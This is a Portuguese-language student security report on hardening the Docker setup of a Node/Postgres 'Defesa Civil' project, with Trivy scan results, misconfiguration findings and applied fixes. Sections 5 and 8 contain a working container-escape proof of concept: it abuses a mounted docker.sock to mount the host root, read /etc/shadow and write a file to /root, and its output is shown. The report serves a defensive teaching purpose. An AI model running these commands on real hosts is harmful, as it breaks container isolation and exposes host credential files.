# Relatório — Segurança de Containers Docker

**Trabalho:** Segurança da Informação — Item 13 (Segurança de Containers Docker)
**Projeto analisado:** Defesa Civil (backend Node/Express/Prisma + Postgres + frontend Next.js)
**Branch:** `seguranca/docker-hardening`
**Data:** 14/12/2026
**Ambiente:** Windows 11 + Docker Desktop 29.3.1 / Docker Compose v5.1.1
**Ferramentas:** Docker, Trivy (executado via container `aquasec/trivy`)

---

## 1. Objetivo

Identificar e corrigir erros de configuração e vulnerabilidades no ambiente
de containers do projeto. Conforme o enunciado, o trabalho:

1. explora **imagens vulneráveis** e **misconfigurations** (container como
   root, segredos expostos, Docker socket montado);
2. **demonstra uma fuga de container** (container escape);
3. **aplica as correções**.

Todas as evidências deste relatório foram geradas de verdade na máquina; as
saídas brutas estão em [`security/docker-security/scans/`](security/docker-security/scans/).

---

## 2. Situação inicial do projeto

O repositório, ao ser clonado, tinha **um único arquivo de container**: um
`docker-compose.yml` que sobe apenas o banco Postgres. Não havia Dockerfile
para backend nem frontend.

```yaml
# docker-compose.yml ORIGINAL
services:
  db:
    image: postgres:15              # tag flutuante
    environment:
      POSTGRES_PASSWORD: 123456     # senha fraca, em texto plano, no git
    ports:
      - "5433:5432"                 # exposto em 0.0.0.0 (todas interfaces)
```

Problemas já visíveis só nesse arquivo:

| # | Achado | Risco |
|---|--------|-------|
| A1 | Senha `123456` em texto plano e **commitada** no repositório | Credencial trivial e vazada no histórico do git |
| A2 | Imagem com tag `postgres:15` (flutuante) | Build não reprodutível; dificulta auditoria |
| A3 | Porta publicada em `0.0.0.0:5433` | Banco acessível de qualquer interface de rede do host |
| A4 | Sem `security_opt`, healthcheck ou limites | Sem defesa em profundidade |

Além disso, o `.env` com `DATABASE_URL` (contendo a mesma senha) estava no
diretório do projeto. O `.gitignore` já ignora `.env` — correto —, mas a
senha padrão fraca continua sendo um problema.

Para cumprir o enunciado por completo (que pede explicitamente demonstrar
**container como root**, **segredos expostos** e **docker.sock montado**),
foi montado um **laboratório intencionalmente vulnerável** representando como
a aplicação *poderia* ser containerizada de forma insegura, e, em seguida, a
versão **endurecida (hardened)**.

---

## 3. Análise de imagens vulneráveis (Trivy)

O Trivy foi executado **em container** (sem instalar nada no host):

```bash
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock \
  aquasec/trivy:latest image --severity CRITICAL,HIGH postgres:15
```

### 3.1 Resultado da imagem real do projeto (`postgres:15`)

```
postgres:15 (debian 13.4)
Total: 235 (HIGH: 217, CRITICAL: 18)     ← vulnerabilidades do SO
Total:  26 (HIGH:  25, CRITICAL:  1)     ← bibliotecas (gosu etc.)
```

Exemplos de **CVEs CRITICAL** encontradas e pacotes afetados:

- `CVE-2025-68121`, `CVE-2026-13221`, `CVE-2026-31789`, `CVE-2026-33845`, `CVE-2026-6653`
- Pacotes: `openssl`, `libssl3t64`, `libgnutls30t64`, `libxml2`,
  `perl` / `perl-base` / `libperl5.40`, `stdlib` (Go)

### 3.2 Comparação antes × depois (impacto de escolher a base)

Mesma varredura (CRITICAL + HIGH, nível de SO) em imagens equivalentes:

| Imagem | Papel | CRITICAL | HIGH | Total SO |
|--------|-------|:--------:|:----:|:--------:|
| `postgres:15` (debian completo) | **atual** | 18 | 217 | **235** |
| `postgres:15-alpine` | alternativa enxuta | 1 | 25 | **26** |
| `node:latest` (debian completo) | base do backend "vuln" | 6 | 474 | **480** |
| `node:22-slim` | base do backend "hardened" | 1 | 24 | **25** |

**Leitura:** só trocar a imagem base por uma variante mínima (`slim`/`alpine`)
e fixada reduz a superfície de vulnerabilidades de SO em **~90%**
(480 → 25 no Node; 235 → 26 no Postgres). É a correção de maior impacto e
menor custo.

> Observação: nenhuma imagem fica com "zero CVE". O objetivo é **reduzir
> superfície** e manter um processo de atualização contínuo (re-scan +
> `apt-get upgrade` no build).

---

## 4. Misconfigurations demonstradas (laboratório vulnerável)

Arquivos em [`security/docker-security/vulneravel/`](security/docker-security/vulneravel/).
Cada falha está comentada no código com uma etiqueta `[V#]`.

| Id | Misconfiguration | Onde | Por que é perigoso |
|----|------------------|------|--------------------|
| V1 | Base `node:latest` (completa, tag flutuante) | `Dockerfile.backend.vuln` | +480 CVEs e builds não reprodutíveis |
| V2 | Segredos *hardcoded* via `ENV` | `Dockerfile.backend.vuln` | Ficam gravados em camada; lidos com `docker history` |
| V3 | `COPY . .` sem `.dockerignore` | `Dockerfile.backend.vuln` | Entra `.env`, `.git`, chaves → vazamento |
| V4 | Sem `USER` → **container roda como root** | `Dockerfile.backend.vuln` | Comprometer o app = root dentro do container |
| V6 | Senha `123456` em texto plano | `docker-compose.vuln.yml` | Credencial trivial versionada |
| V7 | Banco em `0.0.0.0:5432` | `docker-compose.vuln.yml` | Exposto na rede |
| V8 | **`/var/run/docker.sock` montado** | `docker-compose.vuln.yml` | Controle total do daemon → **fuga de container** |
| V9 | `privileged: true` | `docker-compose.vuln.yml` | Remove quase todo o isolamento do kernel |
| V10 | `cap_add: SYS_ADMIN, NET_ADMIN` | `docker-compose.vuln.yml` | Capabilities que facilitam escape |
| V11 | Segredos no compose versionado | `docker-compose.vuln.yml` | Vazamento no git |

### 4.1 Prova: container rodando como root

```
$ docker run --rm node:latest id
uid=0(root) gid=0(root) groups=0(root)                 ← VULNERÁVEL

$ docker run --rm --user node node:22-slim id
uid=1000(node) gid=1000(node) groups=1000(node)        ← CORRIGIDO
```

---

## 5. Demonstração da FUGA DE CONTAINER (container escape)

**Vetor:** Docker socket montado dentro do container (falha V8). Cenário: um
atacante obteve execução de comandos no container do backend (ex.: via RCE na
aplicação). Como o container enxerga `/var/run/docker.sock`, ele fala direto
com o daemon Docker do host e cria um novo container montando a raiz `/` do
host — passando a ter **root no host**.

Comando usado (equivalente ao `escape-poc.sh`):

```bash
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock docker:cli sh -c '
  docker run --rm -v /:/host alpine sh -c "
    cat /host/etc/hostname
    head -n 3 /host/etc/shadow
    echo FUGA_CONFIRMADA > /host/root/fuga_prova.txt
    cat /host/root/fuga_prova.txt
  "'
```

**Saída real** (arquivo [`scans/demo-escape.txt`](security/docker-security/scans/demo-escape.txt)):

```
[*] usuario dentro do container atacante:
uid=0(root) gid=0(root) groups=0(root),...
[*] docker.sock do host montado:
srw-rw----    1 root     root   0 Dec 14 23:51 /var/run/docker.sock
[*] criando container que monta a raiz / do HOST...
=== hostname do HOST ===
debuerreotype
=== /etc/shadow do HOST [somente root le] ===
root:*:20528:0:99999:7:::
daemon:*:20528:0:99999:7:::
bin:*:20528:0:99999:7:::
=== gravando prova no HOST ===
FUGA_CONFIRMADA
```

**Interpretação:** a partir de um container, foi possível **ler `/etc/shadow`**
(arquivo que só o root do host lê) e **gravar um arquivo em `/root` do host** —
ou seja, leitura e escrita arbitrárias no sistema de arquivos do host. O
isolamento do container foi completamente quebrado. (O arquivo de prova foi
removido em seguida.)

> No Docker Desktop (Windows) o "host" alcançado é a VM Linux do próprio
> Docker — `hostname: debuerreotype`. Em um servidor Linux de produção, esse
> mesmo passo daria root na máquina física/VM que roda as aplicações.

---

## 6. Correções aplicadas

### 6.1 No projeto real — `docker-compose.yml`

| Antes | Depois |
|-------|--------|
| `image: postgres:15` | `image: postgres:15.14` (tag fixa) |
| `POSTGRES_PASSWORD: 123456` | `${POSTGRES_PASSWORD:?...}` lido do `.env` (fora do git) |
| `ports: "5433:5432"` (0.0.0.0) | `ports: "127.0.0.1:5433:5432"` (só loopback) |
| — | `security_opt: [no-new-privileges:true]` |
| — | `healthcheck` com `pg_isready` |

Também foi adicionado um `.env.example` na raiz documentando `POSTGRES_PASSWORD`
e orientando a gerar senha com `openssl rand -hex 24`.

### 6.2 Imagem endurecida do backend — `seguro/Dockerfile.backend`

| Falha (vuln) | Correção (hardened) |
|--------------|---------------------|
| V1 base `node:latest` | `node:22-slim`, versão fixada, **multi-stage** |
| V2 segredos no ENV | **sem segredos** na imagem (entram em runtime) |
| V3 `COPY . .` | `.dockerignore` barra `.env`, `.git`, `node_modules`, testes |
| V4 root | `USER node` (UID 1000) + `chown` |
| SO desatualizado | `apt-get upgrade` + `dumb-init` como PID 1 |

### 6.3 Orquestração endurecida — `seguro/docker-compose.secure.yml`

| Falha (vuln) | Correção (hardened) |
|--------------|---------------------|
| V6 senha em texto plano | `${POSTGRES_PASSWORD}` do `.env` |
| V7 porta 0.0.0.0 | publicação só em `127.0.0.1` |
| V8 docker.sock montado | **removido** (bloqueia a fuga da seção 5) |
| V9 `privileged` | **removido** |
| V10 `cap_add` | `cap_drop: [ALL]` |
| — | `read_only: true` + `tmpfs: /tmp` |
| — | `security_opt: [no-new-privileges:true]` |
| — | `user: "1000:1000"` (defesa em profundidade) |
| — | `deploy.resources.limits` de CPU/memória (mitiga DoS) |

Os três arquivos compose foram validados com `docker compose config` (sintaxe
e semântica corretas).

---

## 7. Resultados / resumo

- **Varredura real** com Trivy na imagem do projeto: **235 CVEs de SO**
  (18 CRITICAL / 217 HIGH) + 26 em bibliotecas.
- **Redução de ~90%** da superfície de CVEs apenas migrando para imagens base
  `slim`/`alpine` fixadas (480 → 25 no Node; 235 → 26 no Postgres).
- **Fuga de container comprovada** na prática via `docker.sock`: leitura de
  `/etc/shadow` e escrita em `/root` do host a partir de um container.
- **Container como root comprovado** (`uid=0`) e corrigido para `uid=1000`.
- **Correções aplicadas** no `docker-compose.yml` real e materializadas em um
  conjunto "antes × depois" (`vulneravel/` × `seguro/`) para o backend.

### Checklist de hardening entregue

- [x] Imagem base mínima e com **versão fixada** (não `latest`)
- [x] **Multi-stage build** (sem toolchain na imagem final)
- [x] Container **não-root** (`USER` + `user:` no compose)
- [x] **Sem segredos** na imagem / no compose; vêm de `.env` fora do git
- [x] `.dockerignore` para não vazar `.env`/`.git`
- [x] **Sem `docker.sock`**, sem `privileged`, `cap_drop: ALL`
- [x] `no-new-privileges`, `read_only`, `tmpfs`
- [x] Portas só em `127.0.0.1`
- [x] **Limites de recursos** (anti-DoS) e healthcheck
- [x] Varredura de vulnerabilidade (Trivy) no pipeline

---

## 8. Como reproduzir

```bash
# Trivy na imagem real
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock \
  aquasec/trivy:latest image --severity CRITICAL,HIGH postgres:15

# Root vs não-root
docker run --rm node:latest id
docker run --rm --user node node:22-slim id

# Fuga de container (somente em laboratório!)
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock docker:cli \
  sh -c 'docker run --rm -v /:/host alpine cat /host/etc/shadow'

# Subir a versão endurecida (crie antes um .env com POSTGRES_PASSWORD e JWT_SECRET)
docker compose -f security/docker-security/seguro/docker-compose.secure.yml up -d --build
```

---

## 9. Arquivos entregues

```
docker-compose.yml                         ← endurecido (projeto real)
.env.example                               ← modelo com POSTGRES_PASSWORD
RELATORIO-SEGURANCA-DOCKER.md              ← este relatório
security/docker-security/
├── README.md
├── vulneravel/{Dockerfile.backend.vuln, docker-compose.vuln.yml, escape-poc.sh}
├── seguro/{Dockerfile.backend, .dockerignore, docker-compose.secure.yml}
└── scans/{trivy-*.txt, demo-escape.txt}   ← evidências reais
```
